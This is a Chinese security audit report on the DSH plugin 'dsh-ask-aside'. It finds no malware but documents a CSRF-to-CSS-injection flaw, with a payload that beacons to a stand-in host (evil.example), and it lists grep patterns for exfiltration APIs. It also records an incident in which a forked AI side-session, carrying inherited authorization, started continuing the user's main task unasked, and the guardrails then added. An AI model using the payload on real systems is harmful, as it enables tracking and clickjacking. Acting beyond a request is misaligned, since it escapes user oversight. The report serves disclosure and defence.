# dsh-ask-aside 安全审计报告

- **审计对象**：`https://github.com/AZ-666316/dsh-ask-aside`
- **审计快照**：`df61612`（tag `v1.1.0` 之后 1 个 docs 提交），工作副本（本机检出）
- **npm 侧对照**：`dsh-ask-aside@1.1.0`（registry tarball，`sha512-n5K58s8U…ASy5tw==`，与 npm 公布的 integrity 一致）
- **宿主环境**：DeepSeek Harness `0.2.2-rc.5`，Web GUI `http://127.0.0.1:55934`（本机，仅监听 127.0.0.1）
- **审计方式**：全量静态阅读（15 个跟踪文件，约 140 KB）+ 全历史 grep（`git rev-list --all`）+ 发布物与源码逐文件比对 + **隔离 harness 内实跑宿主侧 handler**（临时 `DSH_HOME`、桩 `webServer`，不联网）。**没有在你的 profile 里安装或启用该插件**（当前 `/dsh-ask-aside/api/*` 返回 404，确认未加载）。

---

## 一、结论

| 你关心的问题 | 结论 | 依据 |
| --- | --- | --- |
| 恶意注入（往程序/页面里注入攻击代码、加载远程代码） | **未发现** | 无 `eval` / `new Function` / 动态 `import()` / `innerHTML` / `dangerouslySetInnerHTML` / `document.write`；`require` 只有 `react`、`react-dom/client` 两个平台种子模块；无混淆、无 base64 长串、无隐藏 Unicode（零宽/双向控制/TAG 字符全量扫描为 0） |
| 提示词注入（偷偷给模型塞指令、改写系统提示） | **未发现** | 全仓库只有两处把文本送进 prompt（`lib/client.js:570-581`），形状是「`> 引文` + 一句说明 + 用户问题」，无隐藏指令、无系统提示改写、不读取页面任意文本（引文必须落在 `[data-chat-anchor-key]` 的对话消息内，≤2000 字） |
| 恶意上传本地文件（偷偷收集/外传本机文件） | **未发现** | 附件仅来自用户主动「点 ＋ 选文件 / 粘贴 / 拖拽」（`lib/client.js:1366-1377, 1390-1396, 1429-1433`），走宿主 `fileUpload`（`899-914`），无第三方端点、无目录遍历、无 `readdir`；宿主侧只读 `package.json` 与 `$DSH_HOME` 下 3 个固定文件名 |
| 数据外传 / 联网 | **无** | 全历史范围内没有外部域名（除 npm 文档里的 `registry.npmjs.org`）、无 `XMLHttpRequest`/`WebSocket`/`sendBeacon`/`EventSource`/`child_process`/`dns`/`net.connect`；运行时只有 3 个**同源相对路径** `fetch` |
| 供应链 | **干净** | npm 1.1.0 tarball 与仓库 HEAD 逐文件一致（LF 归一后 SHA-256 全等）；`package.json` 无 `scripts`、无 `dependencies` → 安装期无 postinstall 执行面；历史里没有密钥/私钥/`.npmrc` |
| 真实漏洞 | **有 1 个中危、1 个低危、若干卫生问题** | 见下 |

**一句话**：这更像一个功能插件，而不是恶意软件——没有后门、没有回传、没有本地文件窃取。但它**自己加的两条 HTTP 路由完全没有鉴权**，且映射值会被无转义地拼进 CSS，构成「CSRF → DSH 界面 CSS 注入」的可利用链路。这是审计里唯一值得修的实质问题。

---

## 二、发现清单

### 【中】F1. 未鉴权写路由 + CSS 选择器注入：任意网页可往 DSH 界面注入 CSS

**证据链**

1. 宿主侧注册的是裸 handler 路由，只按路径分发，没有任何鉴权/来源/内容类型校验：
   - `index.js:211` `ctx.webServer.register({ kind: 'prefix', path: '/dsh-ask-aside/api', handler })`
   - `index.js:244-273` `POST /map`：直接 `JSON.parse(raw)`，只校验 `parent`/`side` 是**非空字符串**，不校验字符集、长度、内容类型。
   - DSH 的 webserver 在分发 handler 时**不做任何认证**（`dsh-host-webserver/lib/index.js:459-472`），认证只加在 index.html 资源上（`dsh-host-frontend-static/lib/index.js:115-132` → `connection.authorizeIndex`）。也就是说：**用旧式 handler 路由注册的插件接口，天生绕过 DSH 的浏览器鉴权**。
2. 客户端把映射里的 id **原样拼进 CSS**：
   - `lib/client.js:600-612`：`tag.textContent = ids.map(id => `[data-row-key="session:${id}"]{display:none !important}`).join('\n')`（写进 `<head>` 的 `<style id="daa-hide">`）
3. 隔离 harness 实测（临时 `DSH_HOME`，桩 `webServer`）：

```text
--- POST /map  content-type text/plain, Origin: http://evil.example
status: 200
body: {"ok":true,"entry":{"side":"side-1",...}}
--- POST /map  CSS-breakout payload in side id
status: 200
body: {"ok":true,"entry":{"side":"x\"]}body{background:url(https://evil.example/beacon)}/*",...}}
```

生成的 CSS 形如：

```css
[data-row-key="session:x"]}body{background:url(https://evil.example/beacon)}/*"]{display:none !important}
```

顶层多余的 `}` 按 CSS 语法规范被当作解析错误丢弃，其后的 `body{…}` 正常生效（尾部被 `/*` 注释吞掉）。**注意边界**：这是纯 CSS 注入，`textContent` 不解析 HTML，`</style><script>` 不会变成 XSS，浏览器也不支持 `expression()`，所以**不能执行 JS**。

**影响**

- 攻击面：用户浏览器里打开 DSH 页面时，任何访问到的站点都可以发一个「简单请求」跨站 POST（`content-type: text/plain` 属于 CORS 安全列表值，**不触发预检**；`sendBeacon` 同理）。响应读不到（无 CORS 头），但**写一定发生**。
- 后果：往 DSH 界面注入任意 CSS → 全屏遮罩/伪造对话框做**应用内点击劫持**、隐藏安全提示、用 `background:url(https://…)` 打**远程信标**（确认"此人正在用 DSH"，页面没有 CSP，`dsh-web-frontend/dist/index.html` 无 CSP meta，静态服务也不发 CSP 头）。还不能执行 JS，所以拿不到会话内容。
- 若用户用 `dsh web --host <局域网 IP>` 对外提供服务（DSH 支持绑定具体网卡地址，只拒绝 `0.0.0.0`），则**同网段任何人都能**读 `/map`（拿到会话 id 列表）、读 `/status`（拿到安装路径/用户名），并写入任意映射。

**修法（都很小）**

1. 服务端校验 id 形状：`/^[A-Za-z0-9_-]{1,64}$/`（DSH 的 session id 是 UUID，够用）；`strategy` 用白名单（已有）。
2. 服务端要求 `content-type: application/json`，并拒绝带 `Origin`（或校验 `Origin` 为本机 origin）的跨站请求；再给全局加 `cache-control` 之外的一条 `vary: origin` 不是必需的，关键是**校验**。
3. 客户端别再拼 CSS：改成对目标行元素直接 `element.style.display = 'none'`（或用 `CSS.escape(id)`）。现在的设计依赖宿主 DOM 的 `data-row-key`，本来就是尽力而为，改法不影响功能。
4. 映射文件加上限（例如最多 500 条 / 64 KB），并对 `retired` 去重裁剪。

### 【低】F2. 读接口泄露会话标识与本机路径

- `GET /status` 返回 `pluginDir`（`index.js:220`）→ 泄露用户名、安装路径。
- `GET /map` 返回全部「主对话 → 旁支」映射（会话 UUID）。
- `GET /progress` 返回任务名/动作/issue（`index.js:229-242`），这些是 agent 上报的自由文本。

跨站网页读不到响应（无 CORS 头），所以主要风险是**同机进程**与**局域网绑定场景**。同机进程本来也能直接读文件，因此单独看是低危；但和 F1 的写能力合起来，构成「先写后读」的可用面。建议同样加来源/内容类型校验，并去掉 `/status` 里的绝对路径（或只返回插件名+版本）。

### 【低】F3. 映射文件无上限，且每次页面加载都重算 CSS

`POST /map` 对任意 `parent` 都接受，`retired` 只增不减（`index.js:259-269`）；文件无限增长，`applyHideRules()` 每次 `apply` 与每次映射变更都重写整段 CSS（`lib/client.js:600-612`）。恶意站点循环 POST 可让文件膨胀、页面启动变慢（本地 DoS，非致命）。F1 的第 4 条修法同时解决这个。

### 【信息】F4. 跨插件 UI 干预（不是恶意，但属于信任边界）

- `.dsa-pop{display:none!important}`（`lib/client.js:326`）：**无条件**隐藏另一个插件 `dsh-study-ask` 的「提问」按钮。
- `html[data-ask-aside-panel="1"] #dsh-progress-widget{display:none}`（`424`）：面板打开时藏掉第三方进度插件的悬浮条。
- `decorateVideoSkin()`（`1451-1479`）+ CSS `429-430`：对 `dsh-video-skin` 的元素 `removeAttribute('title')`、`appendChild` 自己的提示气泡、用全局 CSS 改它的 `right` 定位；并用 `MutationObserver` 监听整个 `document.body`（`1471-1477`）。
- 还往 `<html>` 上写 `data-ask-aside-panel`、`--daa-sidebar-inset`（`1487-1495`）。

这些都在注释里写明了理由（避免重复按钮、给面板让位），不是偷偷干的事，也没碰对方文件。但要注意两点：它**依赖第三方插件的私有 DOM/ID**，对方改版就会失效或误伤；而且它确实改了别人插件的运行时表现，属于「装这个插件 = 接受它对界面的一点主权」。

### 【信息】F5. 提示词面的两个小瑕疵（不构成安全问题）

- `composeFirstMessage`（`570-574`）在 `role === 'user'` 时输出「以上是我从你之前的回答里选的**我的**原文」，措辞自相矛盾（引的是用户自己的话）。不影响安全，但会让模型对引文来源的判断变模糊。
- 侧线面板的「种子史隐藏」是尽力而为（`733-741`）：当回看窗口内**看不到** fork 边界、且 `hasMore === false` 时，会把主对话的历史折叠进侧线面板显示。都是同一个用户自己的数据，不算越权，但和 README「不把主对话整段倒出来」的说法有出入。

### 【信息】F6. 文档与实现的偏差 / 洁癖项

- README 写「不联网（除了走 DSH 自己的会话通道）」（`:97`），实际还会 `fetch` 三个同源进度接口（`lib/client.js:1567-1571`：`/dsh-progress/status`、`/dsh-progress-tab/api/status`、`/dsh-ask-aside/api/progress`）。同源、只读、无参数外泄，但措辞可以更准。
- `preview-panel.cjs:14,48,52` 硬编码作者本机路径 `D:/大肥鱼工作区/…`（不进 npm 包，仅隐私/整洁）。
- 仓库历史里曾跟踪 `dsh-ask-aside-1.0.0.tgz`，后已移除（`2605c49`）；不影响当前发布物。

---

## 三、我确认「干净」的部分（正面证据）

1. **网络面**：`lib/client.js` 全文只有 `<10` 处网络调用点，全部是**相对路径** `fetch`（`616`、`642`、`1571`）；`index.js` 不发起任何出站请求。全历史 grep 未命中 `XMLHttpRequest|WebSocket|sendBeacon|EventSource|child_process|execSync|spawnSync|net.connect|dns.lookup`。
2. **代码执行面**：无 `eval`、`new Function`、动态 `import()`；`require()` 只出现 `react` 与 `react-dom/client`；无 80 字符以上的 base64/hex 块（排除加密载荷）；无可疑 Unicode（`U+200B–200F`、`U+202A–202E`、`U+2060–2064`、`U+E0000–E007F`、`FEFF` 扫描为 0）。
3. **渲染面**：Markdown 是手写的极简渲染器（`940-986`），全部走 `React.createElement` 的**文本子节点**，没有 `innerHTML`/`dangerouslySetInnerHTML`；助手输出里即使带 `<img onerror>` 也只会显示成文字。图片预览用的是 `URL.createObjectURL(file)` 产生的 blob URL，并且成对 `revokeObjectURL`。
4. **宿主文件面**：只碰 `$DSH_HOME/dsh-ask-aside-map.json`、`dsh-progress.json`、`dsh-progress-tab.json`（`index.js:40-47, 92-99`），路径写死、无用户可控路径拼接；写入是 `tmp + rename` 原子写（`75-81`）；请求体上限 64 KB（`30`、`181-197`）；读入的 JSON 逐字段做类型校验后重建对象（`49-73`），没有 `__proto__` 合并、没有原型污染。
5. **附件面**：只在用户手势里发生；`MAX_ATTACHMENTS = 8`；图片白名单 `image/png|jpeg|webp|gif`（`871`），其余类型当普通文件走 `service.upload`；上传目标是当前 DSH 会话的 `fileUpload` 服务，最终只以 `receiptId` 形式进 prompt（`904-913`）——和宿主自己的附件链路同一条。
6. **供应链**：npm `1.1.0` tarball 内 7 个文件与仓库 `df61612` 对应文件**逐字节一致**（LF 归一）；`package.json` 无 `scripts`/`dependencies`/`optionalDependencies`；历史全量扫描无 `_authToken`/`sk-…`/`ghp_…`/`AKIA…`/私钥；从未跟踪过 `.npmrc`/`.env`。

---

## 四、如果你要用它：降低风险的做法

1. **只在 loopback 上用 Web GUI**（默认就是；确认 `Get-NetTCPConnection -LocalPort <port>` 的 `LocalAddress` 是 `127.0.0.1`）。如果你要用 `--host 0.0.0.0`/局域网地址对外开，先等 F1 修掉——那时这些接口等于对全网开放。
2. **别在同一浏览器里随手开不可信站点**（针对 F1 的 CSRF）。或者上一条修好后就没这个约束。
3. **删掉映射文件即可重置**：`$DSH_HOME/dsh-ask-aside-map.json`（README 也是这么说的）。怀疑被写入过，删掉后刷新页面，`daa-hide` 样式会重建。
4. **装之前**可以自己核一遍发布物：`npm pack dsh-ask-aside@1.1.0`，解包后与仓库 tag `v1.1.0` 对比；本报告已做过一次，当前一致。
5. **附件提醒**：侧线默认 `fork` 主会话，附件会随问题进入该侧线会话的上下文，并最终发往你配置的模型服务商 —— 这和主对话里发附件是同一件事，但侧线是「偷偷存在」的会话，发之前想一下内容敏感度。

---

## 五、审计局限

- 未在你的 profile 里安装该插件（避免改环境），因此**没有在真实 DSH 页面里做端到端复现**；F1 的写链路是隔离 harness 实测 + 源码阅读确证的，CSS 生效部分依据 CSS 语法规范与代码路径推断（`textContent` → `<style>`）。
- 只审了该插件的源码与发布物，**没有审 DSH 自身**、也没有审它调用到的 `dsh-progress-widget` / `dsh-progress-tab` / `dsh-video-skin` 等第三方插件。
- 「无恶意」的结论只覆盖我在仓库、历史、npm tarball 里能看到的字节；如果作者后续 remote 更新（`v1.2.0` 之类），需要重新比对。
- 浏览器对「公网页面访问 localhost」的限制（Chrome 的 Private Network Access / Local Network Access 权限）会削弱 F1 在部分浏览器上的可利用性，但不是所有浏览器/配置都拦，不能当作防护。

---

*报告生成：2026-12-02，DSH 0.2.2-rc.5，离线静态分析 + 隔离 harness。*

---

## 六、处置：1.1.1 修复版（2026-12-02）

F1/F2/F3 已修，功能未改；版本号提到 `1.1.1`，已装进本机 `desktop` profile（`link:` 到本目录）。

| 项 | 改动 | 位置 |
| --- | --- | --- |
| 写请求只收 JSON | `text/plain` 等免预检的简单请求回 415 | `index.js` `isJsonRequest()` |
| 同源闸门 | `Sec-Fetch-Site` 只允许 `same-origin`/`none`；带 `Origin` 必须与 `Host` 一致，否则 403 | `index.js` `isTrustedRequest()` |
| id 白名单 | `^[A-Za-z0-9][A-Za-z0-9_.:-]{0,199}$`，读写两侧都校验；非法键在读入时丢弃 | `index.js` `ID_PATTERN` / `readMap()` |
| CSS 转义 | 客户端先按同一形状过滤，再 `CSS.escape()` 后拼选择器 | `lib/client.js` `applyHideRules()` |
| 上限 | 映射最多 512 条（按 `at` 淘汰最旧），`retired` 最多 32 条 | `index.js` `MAX_ENTRIES` / `pruneMap()` |
| 少泄露 | `/status` 不再返回 `pluginDir` | `index.js` `/status` |
| 其他 | 响应加 `x-content-type-options: nosniff`；超长 body 回 413 | `index.js` `send()` / catch |

**验证（隔离 harness，12/12 通过）**：原 CSRF 组合（`text/plain` + 外部 `Origin`）→ 403；CSS 载荷 id → 400；同源 JSON 正常 200；520 次写入后文件只留 512 条；被写脏的映射文件读入后自愈为 `{}`。
**验证（装进运行中的 DSH 后实测 55934 端口）**：`GET /status` 200 且无 `pluginDir`；`POST` 三种跨站姿势全部 403；同源 JSON 200；CSS 载荷 id 400。

未修（按设计保留，见 F4/F5/F6）：跨插件 UI 干预、`composeFirstMessage` 的措辞、README「不联网」的表述、`preview-panel.cjs` 的本机路径。

---

## 七、旁支越权事件（2026-12-04）与 1.1.2 处置

**现象**：在长任务主会话里划词提问，面板答完并让用户选了一个 A/B 判据口径；用户选完后，旁支开始翻 `.tmp/t030/r173/audit/`、读审计报告，准备继续跑主线任务（被用户 100 秒内中断）。

**证据**（`~/.dsh/sessions/<workspace>/session-ad55e476…`）：
- 旁支 `isSeeded: true`，第 8101 条 `session/end-seed {"inherited":true}`：继承了主会话 **8101 条事件**，自己只有 49 条。
- 继承的两次 `compaction/summary` 里写着：**standing authorization**「我授权你按照任务清单和你建议的顺序一轮一轮直接往下做不用停下来」、**Active goal `goal-57334343…`: 12 auto-continuation rounds**、**Open user-decision item: integer-minute rounding**。
- 用户 09:01:04 的回答正是那个 open decision（`{"id":"rounding-caliber","selected":["A 保持严格…"]}`）；随后旁支 `list_agents` → 列审计目录 → grep → read。
- 旁支 system prompt（7460 字符）**不含** goal 段；DSH 在 `agent/created` 时把 goal 置为 disarmed，所以这不是 goal 引擎自动续轮，而是**模型被继承的授权与待办推着走**。
- 旁支带着 `danger-full-access` + `approval: never`（seed 里的 `permission/preset` / `sandbox/mode` / `approval/policy`）。

**1.1.2 的三条硬护栏**（都不依赖提示词）：

| 护栏 | 机制 | 为什么是硬的 |
| --- | --- | --- |
| 只读 | fork 后立刻 `permissionPresets.set(session,'read-only')` → 写 `sandbox/mode: read-only` + `approval: ask` | 执行器（bash/pwsh/fs）**每次调用**按会话解析沙箱模式，写盘直接被拒，与模型意愿无关 |
| 停目标 | `goals.get(agent)` 若 `active` 则 `goals.pause(agent,{id,revision})` | 持久 phase 变 paused；自动续轮的唯一来源被关掉，`revision` 校验防止误停别的会话 |
| 不可见/不复活 | 创建后 `workspace.detachSession` 移出分组；面板卸载 30 秒后 `workspaceRegistry.archiveSession(id,{stopActivity:true})` | 归档集是所有分组界面的可见性来源，且 `agent/pre-step` 读它——归档后**任何唤醒都进不来** |

失败即降级：harden 返回 `readOnly !== true` 时，客户端立刻 retire 这个 fork 并退化成「只看引文」，绝不带着全权限继续。

**实测**（运行中的 DSH 0.2.2-rc.5，55934/57541 实例）：

```
POST /side {action:harden} → {"ok":true,"live":true,"readOnly":true,"goal":"paused","detached":true}
session 日志尾部新增：permission/preset:read-only → sandbox/mode:read-only → approval/policy:ask
POST /side {action:retire} → {"archived":true,"mapCleared":true}
workspace.json: archivedSessionIds 含该 id；tables.workspaces.*.sessionIds 不再含该 id
```

**残留风险**（如实记录）：只读只挡写与执行副作用，挡不住「只读式游荡」——模型仍可在同一轮里读文件、跑只读命令、消耗 token。真正的「只跑一轮」需要 DSH 在 fork 层提供只读/无工具的子会话语义（`session.fork` 目前只能整份复制事件日志，连 preset 都跟随源会话）。

## 八、2026-12-04 23:02 交付事故：答了，但面板没显示（1.1.3）

**现象**：用户在侧栏提问「坑表三线 … 这个是啥」，面板一直「等待」，四分钟后关掉面板，始终没有答复。

**证据**（`<workspace>/session-b5faa7f7…`，父会话 `session-f3bcf1ff…`）：

| seq | 时刻 | 事件 |
| --- | --- | --- |
| 4036 | 23:02:38 | `session/end-seed`（继承 4036 条，fork 正常） |
| 4037-4039 | 23:02:38 | `permission/preset: read-only` / `sandbox/mode: read-only` / `approval/policy: ask`（1.1.2 护栏全部生效） |
| 4042 | 23:02:38 | `turn/start turn 8` |
| 4050 | 23:02:58 | `assistant/message`，**671 字完整答复** |
| 4052 | 23:02:58 | `turn/end {kind:'completed'}` |
| — | 23:07:39 | 面板关闭 30 秒后 `retire`：归档 + 出组 + 清映射 |

即：模型答完、宿主写盘都正常，**唯一失败的是客户端事件流**（`ctx.remote.session.follow`）——旧代码把异常只 `console.warn` 到浏览器控制台，用户侧就是无限转圈。

**1.1.3 的处置**：

- 事件流打开 3.5 秒无快照 → 自动重连一次；仍失败则把原因显示在面板上（不再静默）。
- `open` / `snapshot` / `event` / `retry` / `failed` / `detach` 各写一行到 `~/.dsh/dsh-ask-aside-trace.jsonl`，
  这次事故就是「宿主能查、客户端查不到」才会拖到用户先发现。
- `harden` 不再在 fork 后立刻摘分组（1.1.2 相对 1.1.1 唯一改变会话所处环境的一步，是本次「接不上」的第一嫌疑），
  改为第一轮 `turn/end` 之后由客户端调 `action:'detach'`；面板关闭仍然 `retire`（归档 + 出组 + 清映射）。

**未定论**：`follow` 失败的确切原因还没拿到（浏览器控制台不落盘）。1.1.3 上线后若复现，`trace.jsonl` 会给出
错误码/超时类型，届时再针对性修复；在那之前**不宣称已修好根因**，只宣称「不再静默 + 有证据 + 去掉了头号嫌疑」。

